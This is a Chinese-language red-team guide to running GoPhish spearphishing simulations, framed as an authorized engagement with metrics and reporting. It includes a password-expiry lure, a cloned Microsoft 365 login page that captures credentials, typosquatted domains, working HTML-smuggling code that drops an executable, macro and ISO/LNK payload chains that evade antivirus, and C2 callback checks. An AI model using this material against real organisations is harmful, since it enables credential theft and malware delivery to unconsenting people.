# 鱼叉式钓鱼（Spearphishing）模拟活动工作流程

## 工作流程 1：GoPhish 活动配置

### 步骤 1：安装和配置 GoPhish
```bash
# 下载 GoPhish
wget https://github.com/gophish/gophish/releases/latest/download/gophish-v0.12.1-linux-64bit.zip
unzip gophish-v0.12.1-linux-64bit.zip -d /opt/gophish
cd /opt/gophish

# 为管理面板生成 SSL 证书
openssl req -newkey rsa:2048 -nodes -keyout gophish.key -x509 -days 365 -out gophish.crt

# 编辑 config.json
# 将 admin_server listen_url 设置为 0.0.0.0:3333
# 将 phish_server listen_url 设置为 0.0.0.0:443

# 启动 GoPhish
./gophish
```

### 步骤 2：配置发送配置文件
```
名称：Red Team SMTP
SMTP From: it-support@targetcorp-helpdesk.com
Host: mail.phishing-infra.com:587
Username: operator@phishing-infra.com
Password: [安全密码]
忽略证书错误：否
头部：
  X-Mailer: Microsoft Outlook 16.0
  Reply-To: it-support@targetcorp-helpdesk.com
```

### 步骤 3：创建邮件模板
```html
主题：[需要操作] 密码过期通知 - {{.FirstName}}

亲爱的 {{.FirstName}} {{.LastName}}，

您的企业密码将在 24 小时内过期。为维持对公司资源的访问，
请立即通过我们的安全门户更新您的密码。

<a href="{{.URL}}">立即更新密码</a>

这是 IT 安全部门发送的自动消息。
请在 {{.BaseRecipient}} 失去访问权限之前完成此操作。

此致
IT 安全团队
{{.Tracker}}
```

### 步骤 4：创建着陆页
```
导入站点：https://login.microsoftonline.com
捕获提交的数据：是
捕获密码：是
重定向至：https://portal.office.com（凭据捕获后）
```

### 步骤 5：配置目标组
```
从 CSV 导入：
名字, 姓氏, 邮箱, 职位
John,Smith,john.smith@targetcorp.com,IT 经理
Jane,Doe,jane.doe@targetcorp.com,人事总监
```

### 步骤 6：启动活动
```
名称：RT-2024-001 密码过期
邮件模板：密码过期通知
着陆页：O365 登录克隆
发送配置文件：Red Team SMTP
目标组：目标组 Alpha
启动日期：[计划日期]
邮件发送截止：[在 4 小时内分批发送]
```

## 工作流程 2：基础设施准备

### 步骤 1：域名选择与注册
```bash
# 研究相似域名（错别字抢注）
# targetcorp.com -> targetcorp-it.com, targetc0rp.com, targetcorp.co

# 域名分类检查
# 使用 Bluecoat/Symantec Site Review 等工具检查分类
# 未分类域名可能被屏蔽

# 通过隐私保护注册商注册域名
# 使用前至少老化 2 周
```

### 步骤 2：邮件认证配置
```bash
# SPF 记录
# 类型：TXT
# 主机：@
# 值：v=spf1 ip4:<邮件服务器IP> include:_spf.google.com ~all

# DKIM 配置
opendkim-genkey -s default -d phishing-domain.com
# 添加 TXT 记录：default._domainkey.phishing-domain.com
# 值：v=DKIM1; k=rsa; p=<公钥>

# DMARC 记录
# 类型：TXT
# 主机：_dmarc
# 值：v=DMARC1; p=none; rsp=100; adkim=s; aspf=s
```

### 步骤 3：SSL 证书配置
```bash
# 使用 Let's Encrypt 获取合法 SSL
certbot certonly --standalone -d phishing-domain.com
certbot certonly --standalone -d login.phishing-domain.com

# 在 GoPhish/Web 服务器中配置证书
```

## 工作流程 3：载荷开发

### HTML 走私（HTML Smuggling）载荷
```html
<!-- HTML 走私 - 绕过邮件网关扫描 -->
<html>
<body>
<script>
// Base64 编码的载荷
var payload = "TVqQAAMAAAAEAAAA..."; // 编码的可执行文件
var binary = atob(payload);
var array = new Uint8Array(binary.length);
for (var i = 0; i < binary.length; i++) {
    array[i] = binary.charCodeAt(i);
}
var blob = new Blob([array], {type: "application/octet-stream"});
var link = document.createElement("a");
link.href = URL.createObjectURL(blob);
link.download = "Update_Required.exe";
link.click();
</script>
<p>您的文档正在下载。如果下载未自动开始，
<a href="#" id="manual-download">点击这里</a>。</p>
</body>
</html>
```

### 启用宏的文档工作流程
```
1. 创建外观合法的文档模板
2. 添加 VBA 宏用于载荷执行：
   - AutoOpen() 或 Document_Open() 触发器
   - 使用 PowerShell 或 certutil 下载载荷
   - 从 %TEMP% 目录执行载荷
3. 针对目标已知的 AV/EDR 方案测试
4. 混淆宏代码以绕过静态分析
```

### ISO/LNK 载荷链
```
1. 创建包含以下内容的 ISO 文件：
   - 外观合法的 LNK 快捷方式
   - 隐藏的 DLL 或可执行载荷
   - 诱饵文档以满足用户期望
2. LNK 文件通过以下方式执行隐藏载荷：
   - rundll32.exe 加载 DLL
   - mshta.exe 执行 HTA
   - PowerShell 下载载荷
3. ISO 在旧版 Windows 上绕过 Mark-of-the-Web（MotW）
```

## 工作流程 4：活动执行与监控

### 发布前检查清单
```
- [ ] 域名已老化并完成分类
- [ ] SPF/DKIM/DMARC 已配置
- [ ] SSL 证书已安装
- [ ] 邮件模板已测试渲染效果
- [ ] 着陆页功能正常并可捕获数据
- [ ] 载荷已针对目标安全栈测试
- [ ] C2 回调已验证
- [ ] 跟踪像素正常加载
- [ ] 目标列表已最终确定并导入
- [ ] 活动计划已与交战负责人确认
```

### 发布程序
```
1. 向红队操作员发送初始测试邮件
2. 验证投递、渲染和链接跟踪
3. 发送第 1 波：高优先级目标（5-10 名用户）
4. 监控 1 小时 - 检查投递率和打开率
5. 验证无立即屏蔽或隔离
6. 发送第 2 波：剩余目标（在 2-4 小时内分批发送）
7. 前 4 小时持续监控仪表板
8. 检查凭据捕获和载荷执行情况
9. 记录所有交互及时间戳
```

### 实时监控
```
跟踪并记录：
- 邮件投递成功/失败率
- 邮件打开率（跟踪像素）
- 链接点击率
- 凭据提交事件
- 载荷下载事件
- 回调/Beacon 事件
- 用户向 SOC 举报情况
- 投递到交互之间的时间
```

## 工作流程 5：活动后报告

### 指标计算
```
投递率 = （成功投递邮件数 / 发送邮件数）x 100
打开率 = （唯一打开数 / 投递邮件数）x 100
点击率 = （唯一点击数 / 投递邮件数）x 100
凭据捕获率 = （捕获凭据数 / 投递邮件数）x 100
载荷执行率 = （执行载荷数 / 投递邮件数）x 100
举报率 = （举报用户数 / 投递邮件数）x 100
```

### 证据收集
```
对每次成功交互：
1. GoPhish 仪表板显示事件的截图
2. 捕获的凭据（报告中使用哈希而非明文）
3. 显示初始回调的 C2 Beacon 截图
4. 从投递到入侵的事件时间线
5. 显示投递路径的邮件头
```
